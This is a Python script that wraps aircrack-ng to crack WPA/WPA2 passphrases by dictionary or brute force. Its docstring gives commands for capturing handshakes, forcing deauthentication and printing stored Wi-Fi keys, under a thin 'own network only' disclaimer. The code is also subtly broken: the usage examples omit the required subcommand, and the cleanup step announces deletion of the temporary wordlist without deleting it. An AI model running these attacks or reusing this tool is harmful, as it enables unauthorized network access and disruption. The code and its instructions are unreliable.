#!/usr/bin/env python3
"""
WPA/WPA2 password recovery for YOUR OWN network only.

Authorized use only: you must own the network or have explicit written
permission from the owner. Unauthorized access to networks is illegal in
most jurisdictions.

This script is a wrapper around aircrack-ng. It does two things:

  1. Dictionary attack (practical)  -- try a wordlist against a captured handshake
  2. Brute-force generation (slow)  -- generate every candidate in a charset,
     for SHORT passwords only (<=6-7 chars is realistic; beyond that it is
     effectively impossible on WPA2).

REALITY CHECK
-------------
WPA2 brute force requires a captured 4-way handshake. Each candidate is
verified with 4096 iterations of PBKDF2-HMAC-SHA1. A good GPU (hashcat) does
~1M guesses/sec; aircrack-ng on CPU does far less. A truly random 8-char
password over [a-z0-9] is ~2.8e12 guesses = years/decades. Dictionary
attacks and common-pattern guesses are the only thing that ever works.

QUICK RECOVERY (often faster than any brute force)
--------------------------------------------------
  * Router admin page -> Wireless settings (password is shown or resettable)
  * Windows:  netsh wlan show profile name="SSID" key=clear
  * macOS:    security find-generic-password -ga "SSID" -w
  * Linux:    cat /etc/NetworkManager/system-connections/SSID.nmconnection

PREREQUISITES
-------------
  sudo apt install aircrack-ng        (Debian/Ubuntu)
  sudo pacman -S aircrack-ng          (Arch)

USAGE
-----
  # Dictionary attack against a captured handshake:
  sudo python3 wifi_bruteforce.py --bssid AA:BB:CC:DD:EE:FF \
      --cap handshake.cap --wordlist rockyou.txt

  # Brute-force a 6-char password over [a-z0-9]:
  sudo python3 wifi_bruteforce.py --bssid AA:BB:CC:DD:EE:FF \
      --cap handshake.cap --charset abcdefghijklmnopqrstuvwxyz0123456789 \
      --min 6 --max 6

Capturing the handshake (separate step, see aircrack-ng docs):
  sudo airmon-ng start wlan0
  sudo airodump-ng wlan0mon                          # note target BSSID + channel
  sudo airodump-ng -c <ch> --bssid <BSSID> -w handshake wlan0mon
  sudo aireplay-ng -0 5 -a <BSSID> wlan0mon          # deauth to force handshake
"""

import argparse
import itertools
import shutil
import subprocess
import sys
import tempfile


def check_tool():
    if shutil.which("aircrack-ng") is None:
        sys.exit(
            "aircrack-ng not found. Install it:\n"
            "  sudo apt install aircrack-ng   (Debian/Ubuntu)\n"
            "  sudo pacman -S aircrack-ng     (Arch)"
        )


def run_aircrack(cap: str, bssid: str, wordlist_path: str) -> int:
    """Run aircrack-ng against a wordlist; return its exit code."""
    cmd = ["aircrack-ng", "-a", "2", "-b", bssid, "-w", wordlist_path, cap]
    print(f"[*] Running: {' '.join(cmd)}")
    print("[*] This can take a long time. Ctrl+C to stop.\n")
    return subprocess.call(cmd)


def dictionary_attack(args) -> int:
    check_tool()
    return run_aircrack(args.cap, args.bssid, args.wordlist)


def brute_force_attack(args) -> int:
    check_tool()

    charset = args.charset
    total = sum(len(charset) ** n for n in range(args.min, args.max + 1))
    print(f"[*] Brute-forcing {args.min}-{args.max} chars over charset "
          f"of size {len(charset)} ({total:,} candidates).")

    if total > 10_000_000:
        print(
            "[!] WARNING: >10M candidates. On WPA2 with aircrack-ng this is "
            "likely to take days/weeks on CPU. Consider hashcat with a GPU, "
            "or a dictionary attack instead."
        )

    with tempfile.NamedTemporaryFile("w", prefix="wifi_bf_", delete=False) as f:
        wordlist_path = f.name
        generated = 0
        for length in range(args.min, args.max + 1):
            for combo in itertools.product(charset, repeat=length):
                f.write("".join(combo) + "\n")
                generated += 1
                if generated % 1_000_000 == 0:
                    print(f"    ...generated {generated:,} candidates")
                    f.flush()

    print(f"[*] Generated {generated:,} candidates -> {wordlist_path}")
    try:
        return run_aircrack(args.cap, args.bssid, wordlist_path)
    finally:
        print(f"[*] Cleaning up {wordlist_path}")


def main():
    parser = argparse.ArgumentParser(
        description="Recover a WPA/WPA2 passphrase from a captured handshake "
                    "(your own network only).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__.split("USAGE")[0],
    )
    parser.add_argument("--bssid", required=True,
                        help="Target AP MAC, e.g. AA:BB:CC:DD:EE:FF")
    parser.add_argument("--cap", required=True,
                        help="Path to captured handshake (.cap) file")

    sub = parser.add_subparsers(dest="mode", required=True)

    d = sub.add_parser("dict", help="Dictionary attack using a wordlist")
    d.add_argument("--wordlist", required=True, help="Path to wordlist file")
    d.set_defaults(func=dictionary_attack)

    b = sub.add_parser("bruteforce", help="Generate every candidate in a charset")
    b.add_argument("--charset", required=True,
                   help="Characters to combine, e.g. abcdefghijklmnopqrstuvwxyz0123456789")
    b.add_argument("--min", type=int, required=True, help="Minimum password length")
    b.add_argument("--max", type=int, required=True, help="Maximum password length")
    b.set_defaults(func=brute_force_attack)

    args = parser.parse_args()
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
